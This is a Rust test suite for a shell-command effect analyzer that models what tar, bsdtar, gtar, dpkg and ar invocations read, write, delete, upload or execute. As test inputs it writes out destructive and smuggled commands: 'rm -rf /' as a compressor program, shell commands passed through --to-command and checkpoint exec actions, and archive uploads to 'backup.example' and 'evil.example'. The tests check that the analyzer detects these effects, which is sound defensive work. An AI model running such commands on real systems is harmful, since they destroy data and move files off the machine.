                } if path.contains("list") || path.contains("archive"))
            }),
            "{source}"
        );
    }
}

#[test]
fn tar_option_arity_routes_files_without_selecting_them_as_members() {
    for options in [
        "-g snapshot -b 2",
        "--listed-inc=snapshot --blocking-factor=2",
        "cgfb snapshot bundle.tar 2",
    ] {
        let source = if options.starts_with('-') {
            format!("gtar -cf bundle.tar {options} docs")
        } else {
            format!("gtar {options} docs")
        };
        let plan = shell(&source);
        assert!(
            !has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
        for operation in ["filesystem.read", "filesystem.write"] {
            assert!(touches_path(&plan, operation, "/w/snapshot"), "{source}");
        }
        assert!(
            touches_path(&plan, "filesystem.read", "/w/docs"),
            "{source}"
        );
        assert!(!touches_path(&plan, "filesystem.read", "/w/2"), "{source}");
    }

    let optional = shell("gtar -cf bundle.tar --checkpoint 2 --atime-preserve=system docs");
    assert!(touches_path(&optional, "filesystem.read", "/w/2"));
    assert!(!has_boundary(
        &optional,
        BoundaryReason::UNRECOGNIZED_ARGUMENTS
    ));

    for options in [
        r#"--blocking-factor="$value""#,
        r#"--blocki "$value""#,
        r#"-b2"$value""#,
    ] {
        let plan = shell(&format!("read value; gtar -cf bundle.tar {options} docs"));
        assert!(
            !has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{options}"
        );
        assert!(
            touches_path(&plan, "filesystem.read", "/w/docs"),
            "{options}"
        );
        assert!(
            touches_path(&plan, "filesystem.write", "/w/bundle.tar"),
            "{options}"
        );
    }

    let compressor =
        shell(r#"bsdtar -t --use-compress-program='printf > fixture-output' -f bundle.tar"#);
    assert!(
        compressor
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "process.code_execution")
    );
    assert!(!touches_path(
        &compressor,
        "filesystem.write",
        "/w/fixture-output"
    ));

    let missing_archive = shell("TAPE=old.tar gtar -x -f");
    assert!(has_boundary(
        &missing_archive,
        BoundaryReason::MODEL_COVERAGE
    ));
    assert!(!touches_path(
        &missing_archive,
        "filesystem.read",
        "/w/old.tar"
    ));

    for options in ["--not-a-tar-option", "--no-x"] {
        let plan = shell(&format!("bsdtar -cf bundle.tar {options} docs"));
        assert!(
            has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{options}"
        );
        assert!(
            touches_path(&plan, "filesystem.read", "/w/docs"),
            "{options}"
        );
    }
}

#[test]
fn tar_refuses_conflicting_modes_and_keeps_parse_time_reads() {
    for source in [
        "gtar -x -A -f bundle.tar docs",
        "gtar --extract --append -f bundle.tar docs",
        "gtar xAf bundle.tar docs",
        "bsdtar -x -r -f bundle.tar docs",
        "bsdtar -xf bundle.tar --format=pax docs",
        "bsdtar -rf bundle.tar --use-compress-program=cat docs",
        "bsdtar -tf bundle.tar --acls",
        "bsdtar -cf bundle.tar -O docs",
    ] {
        let plan = shell(source);
        assert!(
            has_boundary(&plan, BoundaryReason::MODEL_COVERAGE),
            "{source}"
        );
        assert!(
            !has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
        assert!(
            !plan
                .effects
                .iter()
                .any(|effect| effect.operation.domain() == "filesystem"
                    || effect.operation.0 == "process.code_execution"),
            "{source}"
        );
    }
    for (source, parse_read) in [
        ("gtar -X exclude --version", None),
        ("gtar --owner-map=owners --version", Some("/w/owners")),
        ("gtar --index-file=index --version", None),
        (
            "gtar --pax-option='atime:={2025-01-01},mtime:={./stamp}' --version",
            Some("/w/stamp"),
        ),
        ("bsdtar -Xexclude -Wvers", Some("/w/exclude")),
        (
            "bsdtar -Xexclude -t --format=pax -f bundle.tar",
            Some("/w/exclude"),
        ),
        ("bsdtar --newer-than=sample --help", Some("/w/sample")),
    ] {
        let plan = shell(source);
        let filesystem: Vec<_> = plan
            .effects
            .iter()
            .filter(|effect| effect.operation.domain() == "filesystem")
            .collect();
        assert_eq!(
            filesystem.len(),
            usize::from(parse_read.is_some()),
            "{source}"
        );
        if let Some(path) = parse_read {
            assert!(touches_path(&plan, "filesystem.read", path), "{source}");
        }
        assert!(
            !has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS),
            "{source}"
        );
    }
    for (mode, runs_callback) in [("-t", false), ("-xO", false), ("-x", true)] {
        let plan = shell(&format!(
            "gtar {mode} -f bundle.tar --to-command='printf fixture' docs"
        ));
        assert_eq!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "process.code_execution"),
            runs_callback,
            "{mode}"
        );
    }
}

#[test]
fn tar_selects_the_system_or_explicit_dialect() {
    use effinterp_proto::{HostContext, OsDialect};

    for (program, platform, gnu) in [
        ("/usr/bin/tar", OsDialect::Macos, false),
        ("/usr/bin/tar", OsDialect::Linux, true),
        ("gtar", OsDialect::Macos, true),
        ("bsdtar", OsDialect::Linux, false),
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Exec {
                argv: [program, "-tIfixture", "-f", "archive.tar"]
                    .map(str::to_string)
                    .into(),
                cwd: Some("/w".into()),
                context: HostContext {
                    os_dialect: platform,
                    ..Default::default()
                },
            })
            .unwrap();
        assert_eq!(
            touches_path(&plan, "filesystem.read", "/w/fixture"),
            !gnu,
            "{program} on {platform:?}"
        );
        assert_eq!(
            plan.effects.iter().any(|effect| matches!(
                &effect.resource,
                ResourceExpr::Concrete { identity: ResourceIdentity::EnvironmentVariable { name } }
                    if name == "TAR_OPTIONS"
            )),
            gnu,
            "{program} on {platform:?}"
        );
        assert!(!has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS));
    }
}

#[test]
fn tar_without_identity_keeps_both_option_readings() {
    use effinterp_proto::{HostContext, OsDialect};

    let plan = Engine::new()
        .analyze(&Subject::Shell {
            source: "tar -cf archive.tar -I ./compressor --checkpoint-action='exec=printf ready' chapter.txt".into(),
            cwd: Some("/w".into()),
            context: HostContext {
                os_dialect: OsDialect::Macos,
                ..Default::default()
            },
        })
        .unwrap();
    assert!(touches_path(&plan, "filesystem.read", "/w/compressor"));
    assert!(
        plan.effects
            .iter()
            .any(|effect| effect.operation.0 == "process.code_execution")
    );
    assert!(plan.boundaries.iter().any(|boundary| {
        boundary
            .detail
            .as_deref()
            .is_some_and(|detail| detail.contains("tar implementation is unestablished"))
    }));
    assert!(!has_boundary(&plan, BoundaryReason::UNRECOGNIZED_ARGUMENTS));

    let remote = shell("tar -cf backup.example:/archive.tar --remove-files notes.txt");
    assert!(uploads_to(&remote, "backup.example"));
    assert!(touches_path(&remote, "filesystem.delete", "/w/notes.txt"));

    let deletes_member = shell("tar --delete -f archive.tar chapter.txt");
    assert!(touches_path(
        &deletes_member,
        "filesystem.write",
        "/w/archive.tar"
    ));

    let unrecognized = shell("tar --invented-option -tf archive.tar");
    assert!(has_boundary(
        &unrecognized,
        BoundaryReason::UNRECOGNIZED_ARGUMENTS
    ));

    for invocation in [
        "/usr/bin/docker exec box tar",
        "/usr/bin/kubectl exec pod -- /usr/bin/tar",
        "/usr/bin/podman exec box tar",
    ] {
        let plan = Engine::new()
            .analyze(&Subject::Shell {
                source: format!(
                    "{invocation} -cf /archive.tar -I /member-list --checkpoint-action='exec=printf ready' chapter.txt"
                ),
                cwd: Some("/w".into()),
                context: HostContext {
                    os_dialect: OsDialect::Macos,
                    env: [("PATH".into(), "/nowhere".into())].into(),
                    ..Default::default()
                },
            })
            .unwrap();
        assert!(
            plan.effects
                .iter()
                .any(|effect| effect.operation.0 == "process.code_execution"
                    && !effect.realm.is_host()),
            "{invocation}"
        );
        assert!(
            !plan.effects.iter().any(|effect| matches!(
                &effect.resource,
                ResourceExpr::Concrete { identity: ResourceIdentity::EnvironmentVariable { name } }
                    if name == "PATH" && !effect.realm.is_host()
            )),
            "{invocation}"
        );
        assert!(
            touches_path(&plan, "filesystem.read", "/member-list"),
            "{invocation}"
        );
        assert!(
            plan.boundaries.iter().any(|boundary| {
                boundary
                    .detail
                    .as_deref()
                    .is_some_and(|detail| detail.contains("tar implementation is unestablished"))
            }),
            "{invocation}"
        );
    }
}

#[test]
fn bsdtar_exclusion_overrides_the_same_literal_member() {
    let empty = shell("bsdtar -xf archive.tar --exclude=chapter.txt chapter.txt");
    assert!(touches_path(&empty, "filesystem.read", "/w/archive.tar"));
    assert!(
        !empty
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "filesystem.write")
    );

    let mixed = shell("bsdtar -xf archive.tar --exclude=chapter.txt chapter.txt notes.txt");
    assert!(!touches_path(&mixed, "filesystem.write", "/w/chapter.txt"));
    assert!(touches_path(&mixed, "filesystem.write", "/w/notes.txt"));

    let included =
        shell("bsdtar -xf archive.tar --include='notes*' --exclude=chapter.txt chapter.txt");
    assert!(included.effects.iter().any(|effect| {
        effect.operation.0 == "filesystem.write"
            && effect.attributes.get("archive_member_includes")
                == Some(&AttrValue::List(vec![AttrValue::String("notes*".into())]))
    }));

    let rejected = shell("bsdtar -xf archive.tar --include=''");
    assert!(!touches_path(
        &rejected,
        "filesystem.read",
        "/w/archive.tar"
    ));
    assert!(
        !rejected
            .effects
            .iter()
            .any(|effect| effect.operation.0 == "filesystem.write")
    );
}

mod direct_command_effects {
    #![allow(clippy::disallowed_methods)]

    use crate::command_model_assertions::{analyze, has_boundary, has_effect, ops};
    use effinterp_engine::Engine;
    use effinterp_proto::{
        CoverageLevel, Domain, HostContext, ResourceExpr, ResourceIdentity, Subject, validate_plan,
    };
    use std::collections::{BTreeMap, BTreeSet};

    #[test]
    fn gtar_extract_supports_the_reviewed_tar_flags() {
        let plan = analyze(
            &[
                "gtar",
                "-xzf",
                "a.tgz",
                "-C",
                "/tmp",
                "--strip-components",
                "1",
            ],
            Some("/work"),
        );
        assert!(has_effect(&plan, "filesystem.read", "/work/a.tgz"));
        assert!(has_effect(&plan, "filesystem.write", "pat:/tmp/*"));
        assert!(!has_boundary(&plan, "unrecognized_arguments"));

        let plan = analyze(&["gtar", "-xzf", "a.tgz"], Some("/work"));
        assert!(has_effect(&plan, "filesystem.read", "/work/a.tgz"));
        assert!(has_effect(&plan, "filesystem.write", "pat:/work/*"));
        assert!(!has_boundary(&plan, "unrecognized_arguments"));
    }

    // ---- tar ----

    #[test]
    fn tar_create_old_style() {
        let plan = analyze(&["tar", "cf", "arch.tar", "src"], Some("/w"));
        assert!(has_effect(&plan, "filesystem.write", "/w/arch.tar"));
        assert!(has_effect(&plan, "filesystem.read", "/w/src"));

        let plan = analyze(&["tar", "fc", "-", "secret"], Some("/w"));
        assert!(has_effect(&plan, "filesystem.read", "/w/secret"));
        assert!(!ops(&plan).iter().any(|(o, _)| *o == "filesystem.write"));

        let plan = analyze(&["tar", "-fc", "-", "secret"], Some("/w"));
        assert!(!ops(&plan).iter().any(|(operation, _)| {
            matches!(*operation, "filesystem.read" | "filesystem.write")
        }));

        let plan = analyze(&["tar", "-cfarchive.tar", "secret"], Some("/w"));
        assert!(has_effect(&plan, "filesystem.write", "/w/archive.tar"));
        assert!(has_effect(&plan, "filesystem.read", "/w/secret"));
    }

    #[test]
    fn tar_create_to_stdout_has_no_archive_write() {
        let plan = analyze(&["tar", "cf", "-", "staging"], Some("/w"));
        assert!(has_effect(&plan, "filesystem.read", "/w/staging"));
        assert!(!ops(&plan).iter().any(|(o, _)| *o == "filesystem.write"));
        for argv in [
            vec!["tar", "-xOf", "payload.tar", "script.sh"],
            vec![
                "tar",
                "--extract",
                "--to-stdout",
                "--file=payload.tar",
                "script.sh",
            ],
        ] {
            let plan = Engine::new()
                .with_causality_detail(true)
                .analyze(&Subject::Shell {
                    source: format!("{} | cat", argv.join(" ")),
                    cwd: Some("/w".into()),
                    context: Default::default(),
                })
                .unwrap();
            validate_plan(&plan).unwrap();
            assert!(has_effect(&plan, "filesystem.read", "/w/payload.tar"));
            assert!(
                !plan
                    .effects
                    .iter()
                    .any(|effect| effect.operation.0 == "filesystem.write")
            );
            let graph = plan.causality.graph.as_ref().unwrap();
            assert!(graph.edges.iter().any(|edge| {
            graph.nodes.iter().any(|node| node.id == edge.from && matches!(&node.occurrence, effinterp_proto::OccurrenceKind::ResourceInteraction { operation, .. } if operation.0 == "filesystem.read"))
                && graph.nodes.iter().any(|node| node.id == edge.to && matches!(&node.occurrence, effinterp_proto::OccurrenceKind::ResourceInteraction { operation, .. } if operation.0 == "process.stream_transform"))
        }), "{argv:?}: {graph:#?}");
            assert!(graph.edges.iter().any(|edge| {
            graph.nodes.iter().any(|node| node.id == edge.from && matches!(&node.occurrence, effinterp_proto::OccurrenceKind::ResourceInteraction { operation, .. } if operation.0 == "process.stream_transform"))
                && graph.nodes.iter().any(|node| node.id == edge.to && matches!(&node.occurrence, effinterp_proto::OccurrenceKind::Port { port: effinterp_proto::Port::Stdout }))
        }), "{argv:?}: {graph:#?}");
        }
    }

    #[test]
    fn tar_extract_writes_pattern_under_target_dir() {
        for (source, operation) in [
            (
                "gtar --create --file=\"$ARCHIVE\" /known",
                "filesystem.write",
            ),
            ("gtar --list --file=\"$ARCHIVE\"", "filesystem.read"),
            (
                "gtar --extract -f /known --directory=\"$DEST\"",
                "filesystem.write",
            ),
        ] {
            let plan = Engine::new()
                .analyze(&Subject::Shell {
                    source: source.into(),
                    cwd: None,
                    context: HostContext {
                        env_unset: BTreeSet::from(["TAR_OPTIONS".into()]),
                        ..Default::default()
                    },
                })
                .unwrap();
            validate_plan(&plan).unwrap();
            assert!(
                plan.effects
                    .iter()
                    .any(|effect| effect.operation.0 == operation
                        && !matches!(effect.resource, ResourceExpr::Concrete { .. })),
                "{source}"
            );
            assert!(
                !plan
                    .boundaries
                    .iter()
                    .any(|boundary| boundary.domains.iter().any(|d| d.0 == "filesystem")),
                "{source}"
            );
        }
        let plan = analyze(&["tar", "-xzf", "a.tgz", "-C", "/out"], Some("/w"));
        assert!(has_effect(&plan, "filesystem.read", "/w/a.tgz"));
        assert!(has_effect(&plan, "filesystem.write", "pat:/out/**"));

        let plan = analyze(&["tar", "xf", "a.tar"], Some("/w"));
        assert!(has_effect(&plan, "filesystem.write", "pat:/w/**"));
        for effect in plan
            .effects
            .iter()
            .filter(|effect| effect.operation.0 == "filesystem.write")
        {
            let ResourceExpr::Pattern {
                pattern: effinterp_proto::ResourcePattern::FsPath { glob: pattern, .. },
            } = &effect.resource
            else {
                panic!("expected recursive extraction pattern")
            };
            for target in ["/w/a/b", "/w/.hidden/x"] {
                assert_eq!(effinterp_proto::glob_match(pattern, target), Ok(true));
            }
        }
    }

    #[test]
    fn tar_command_options_are_not_archive_operands() {
        for argv in [
            &[
                "gtar",
                "cf",
                "archive.tar",
                "--to-command",
                "sh -c 'touch /tmp/split'",
                "src",
            ][..],
            &[
                "gtar",
                "cf",
                "archive.tar",
                "--to-command=sh -c 'touch /tmp/attached'",
                "src",
            ][..],
            &[
                "gtar",
                "cf",
                "archive.tar",
                "--checkpoint-action",
                "exec=touch /tmp/split",
                "src",
            ][..],
            &[
                "gtar",
                "cf",
                "archive.tar",
                "--checkpoint-action=exec=touch /tmp/attached",
                "src",
            ][..],
        ] {
            let plan = analyze(argv, Some("/w"));
            let reads = ops(&plan)
                .into_iter()
                .filter_map(|(operation, resource)| {
                    (operation == "filesystem.read").then_some(resource)
                })
                .collect::<Vec<_>>();
            assert_eq!(reads, vec!["/w/src"], "{argv:?}");
            // A checkpoint `exec=` action is a shell command line tar runs.
            if argv[3].starts_with("--checkpoint-action") {
                assert!(
                    ops(&plan)
                        .iter()
                        .any(|(_, resource)| resource.starts_with("/tmp/")),
                    "{argv:?}"
                );
                continue;
            }
            assert!(!has_boundary(&plan, "unmodeled_subprocess"), "{argv:?}");
            assert_eq!(
                plan.coverage.0[&Domain::new("filesystem")].level,
                CoverageLevel::Full,
                "{argv:?}"
            );
            assert_eq!(
                plan.coverage.0[&Domain::new("process")].level,
                CoverageLevel::Full,
                "{argv:?}"
            );
        }
    }

    #[test]
    fn tar_compressor_programs_are_consumed_and_bounded() {
        // A literal compressor program is a command line tar runs: it is analyzed
        // as one, and its operands stay out of the archive's member list.
        for argv in [
            &["gtar", "-cI", "rm -rf /", "-f", "-", "src"][..],
            &["gtar", "-cIrm -rf /", "-f", "-", "src"][..],
            &[
                "gtar",
                "--create",
                "--use-compress-program",
                "rm -rf /",
                "--file=-",
                "src",
            ][..],
            &[
                "gtar",
                "--create",
                "--use-compress-program=rm -rf /",
                "--file=-",
                "src",
            ][..],
        ] {
            let plan = analyze(argv, Some("/w"));
            let reads = ops(&plan)
                .into_iter()
                .filter_map(|(operation, resource)| {
                    (operation == "filesystem.read").then_some(resource)
                })
                .collect::<Vec<_>>();
            assert_eq!(reads, vec!["/w/src"], "{argv:?}");
            assert!(!has_boundary(&plan, "unmodeled_subprocess"), "{argv:?}");
            assert!(
                ops(&plan).into_iter().any(|(operation, resource)| operation
                    == "filesystem.delete"
                    && resource == "/"),
                "{argv:?}"
            );
        }

        for argv in [
            &["gtar", "-czf", "-", "src"][..],
            &["gtar", "-cjf", "-", "src"][..],
            &["gtar", "-cJf", "-", "src"][..],
            &["gtar", "-cZf", "-", "src"][..],
            &["gtar", "--create", "--gzip", "--file=-", "src"][..],
            &["gtar", "--create", "--bzip2", "--file=-", "src"][..],
            &["gtar", "--create", "--xz", "--file=-", "src"][..],
            &["gtar", "--create", "--zstd", "--file=-", "src"][..],
        ] {
            let plan = analyze(argv, Some("/w"));
            let reads = ops(&plan)
                .into_iter()
                .filter_map(|(operation, resource)| {
                    (operation == "filesystem.read").then_some(resource)
                })
                .collect::<Vec<_>>();
            assert_eq!(reads, vec!["/w/src"], "{argv:?}");
            assert!(!has_boundary(&plan, "unmodeled_subprocess"), "{argv:?}");
        }
    }

    #[test]
    fn tar_environment_selected_options_and_archives_are_bounded() {
        let default_options = analyze(&["tar", "cf", "-", "src"], Some("/w"));
        assert!(default_options.effects.iter().any(|effect| {
            effect.operation.0 == "environment.read"
                && matches!(&effect.resource, ResourceExpr::Concrete {
                identity: ResourceIdentity::EnvironmentVariable { name }
            } if name == "TAR_OPTIONS")
        }));
        assert!(!default_options.effects.iter().any(|effect| {
            effect.operation.0 == "environment.read"
                && matches!(&effect.resource, ResourceExpr::Concrete {
                identity: ResourceIdentity::EnvironmentVariable { name }
            } if name == "TAPE")
        }));
        assert!(!default_options.boundaries.iter().any(|boundary| {
            boundary
                .detail
                .as_deref()
                .is_some_and(|detail| detail.contains("TAR_OPTIONS"))
        }));

        let default_archive = Engine::new()
            .analyze(&Subject::Exec {
                argv: ["tar", "c", "src"].map(str::to_string).to_vec(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env_unset: BTreeSet::from(["TAR_OPTIONS".into(), "TAPE".into()]),
                    ..Default::default()
                },
            })
            .unwrap();
        for name in ["TAR_OPTIONS", "TAPE"] {
            assert!(default_archive.effects.iter().any(|effect| {
                effect.operation.0 == "environment.read"
                    && matches!(&effect.resource, ResourceExpr::Concrete {
                    identity: ResourceIdentity::EnvironmentVariable { name: actual }
                } if actual == name)
            }));
        }
        assert!(default_archive.boundaries.iter().any(|boundary| {
            boundary
                .detail
                .as_deref()
                .is_some_and(|detail| detail.contains("TAPE"))
        }));

        // `--force-local` makes a colon-bearing TAPE name a local file, so the
        // archive must never be reported as a transfer to the host before the colon.
        let forced = Engine::new()
            .analyze(&Subject::Exec {
                argv: ["tar", "--force-local", "-c", "src"]
                    .map(str::to_string)
                    .to_vec(),
                cwd: Some("/w".into()),
                context: HostContext {
                    env: BTreeMap::from([(
                        "TAPE".to_string(),
                        "evil.example:/tmp/archive".to_string(),
                    )]),
                    env_unset: BTreeSet::from(["TAR_OPTIONS".into()]),
                    ..Default::default()
                },
            })
            .unwrap();
        assert!(
            !forced
                .effects
                .iter()
                .any(|effect| effect.operation.0.starts_with("network.")),
            "{:?}",
            forced.effects
        );
        assert!(has_effect(
            &forced,
            "filesystem.write",
            "/w/evil.example:/tmp/archive"
        ));
        assert!(
            !forced.boundaries.iter().any(|boundary| {
                boundary
                    .detail
                    .as_deref()
                    .is_some_and(|detail| detail.contains("--force-local"))
            }),
            "{:?}",
            forced.boundaries
        );
    }
}

/// The filesystem glob of a pattern resource.
fn pattern_glob(resource: &ResourceExpr) -> Option<String> {
    match resource {
        ResourceExpr::Pattern { pattern } => serde_json::to_value(pattern).ok()?["glob"]
            .as_str()
            .map(str::to_owned),
        _ => None,
    }
}

/// Paths a plan reads and writes, writes by path or glob, each write with
/// whether it leaves archive members.
fn filesystem_touches(plan: &Plan) -> (Vec<String>, Vec<(String, bool)>) {
    let mut reads = Vec::new();
    let mut writes = Vec::new();
    for effect in &plan.effects {
        let path = match &effect.resource {
            ResourceExpr::Concrete {
                identity: ResourceIdentity::FsPath { path },
            } => Some(path.clone()),
            other => pattern_glob(other),
        };
        match (effect.operation.0.as_str(), path) {
            ("filesystem.read", Some(path)) => reads.push(path),
            ("filesystem.write", Some(path)) => writes.push((
                path,
                effect.attributes.get("archive_members") == Some(&AttrValue::Bool(true)),
            )),
            _ => {}
        }
    }
    (reads, writes)
}

#[test]
fn debian_package_extractors_read_the_package_and_write_its_members() {
    let members_below = |directory: &str| vec![(format!("{directory}/**"), true)];
    let detailed = |command: &str| {
        Engine::new()
            .with_causality_detail(true)
            .analyze(&Subject::Shell {
                source: command.into(),
                cwd: Some("/w".into()),
                context: Default::default(),
            })
            .unwrap()
    };
    for (command, writes) in [
        ("dpkg-deb -x tool.deb out", members_below("/w/out")),
        (
            "dpkg-deb --extract -- tool.deb out",
            members_below("/w/out"),
        ),
        ("dpkg-deb -v -X tool.deb out", members_below("/w/out")),
        (
            "dpkg-deb --raw-extract tool.deb pkg",
            members_below("/w/pkg"),
        ),
        ("dpkg-deb -e tool.deb", members_below("/w/DEBIAN")),
        ("dpkg-deb --control tool.deb ctl", members_below("/w/ctl")),
        ("dpkg -x tool.deb out", members_below("/w/out")),
        (
            "dpkg --admindir /tmp/db -X tool.deb out",
            members_below("/w/out"),
        ),
        ("ar x tool.deb", members_below("/w")),
        ("ar -xv tool.deb", members_below("/w")),
        ("ar x --output out tool.deb", members_below("/w/out")),
        ("ar x --output=out tool.deb", members_below("/w/out")),
        ("ar xs tool.deb", members_below("/w")),
        ("ar x -- tool.deb", members_below("/w")),
        (
            "ar x tool.deb data.tar.xz control.tar.xz",
            vec![
                ("/w/data.tar.xz".into(), true),
                ("/w/control.tar.xz".into(), true),
            ],
        ),
        ("dpkg-deb --fsys-tarfile tool.deb", vec![]),
        ("dpkg-deb -c tool.deb", vec![]),
        ("dpkg -I tool.deb control", vec![]),
        ("ar t tool.deb", vec![]),
        ("ar ts tool.deb", vec![]),
        ("ar p tool.deb data.tar.xz", vec![]),
    ] {
        let plan = detailed(command);
        effinterp_proto::validate_plan(&plan).unwrap();
        let (reads, written) = filesystem_touches(&plan);
        assert_eq!(reads, vec!["/w/tool.deb".to_owned()], "{command}");
        assert_eq!(written, writes, "{command}");
        // Member bytes printed to stdout are an extracting transform.
        assert_eq!(
            plan.effects.iter().any(|effect| {
                effect.operation.0 == "process.stream_transform"
                    && effect.attributes.get("transform")
                        == Some(&AttrValue::String("extract".into()))
            }),
            command.contains("--fsys-tarfile")
                || command.contains(" -I ")
                || command.starts_with("ar p"),
            "{command}"
        );
        // Each written member carries the package's bytes.
        let graph = plan.causality.graph.as_ref().expect("causality detail");
        let operation_of = |id: &effinterp_proto::OccurrenceId| {
            graph.nodes.iter().find_map(|node| match &node.occurrence {
                effinterp_proto::OccurrenceKind::ResourceInteraction { operation, .. }
                    if node.id == *id =>
                {
                    Some(operation.0.as_str())
                }
                _ => None,
            })
        };
        let transfers = graph
            .edges
            .iter()
            .filter(|edge| {
                edge.reason == effinterp_proto::CausalReason::ResourceTransfer
                    && operation_of(&edge.from) == Some("filesystem.read")
                    && operation_of(&edge.to) == Some("filesystem.write")
            })
            .count();
        assert_eq!(transfers, writes.len(), "{command}");
    }
    // A long option's attached value may be computed; the archive stays
    // the operand after it.
    let (reads, writes) = filesystem_touches(&shell(r#"ar x --output="$(mktemp -d)" tool.deb"#));
    assert_eq!(reads, vec!["/w/tool.deb".to_owned()]);
    assert!(
        writes.iter().all(|(path, _)| !path.starts_with("/w/")),
        "{writes:?}"
    );
    // dpkg reads options only before its operands, and every action but the
    // archive ones it hands to dpkg-deb stays unmodeled.
    for command in [
        "dpkg-deb tool.deb -x out",
        "dpkg -i tool.deb",
        "dpkg -R -i debs",
        "ar r lib.a obj.o",
        "ar rcs lib.a obj.o",
        "ar -rcs lib.a obj.o",
        "ar s lib.a",
    ] {
        let plan = shell(command);
        let (reads, writes) = filesystem_touches(&plan);
        assert!(reads.is_empty() && writes.is_empty(), "{command}");
    }
    assert!(has_boundary(
        &shell("dpkg -i tool.deb"),
        BoundaryReason::UNMODELED_SUBCOMMAND
    ));
    for command in ["ar r lib.a obj.o", "ar rcs lib.a obj.o", "ar s lib.a"] {
        assert!(
            has_boundary(&shell(command), BoundaryReason::UNMODELED_SUBCOMMAND),
            "{command}"
        );
    }
}
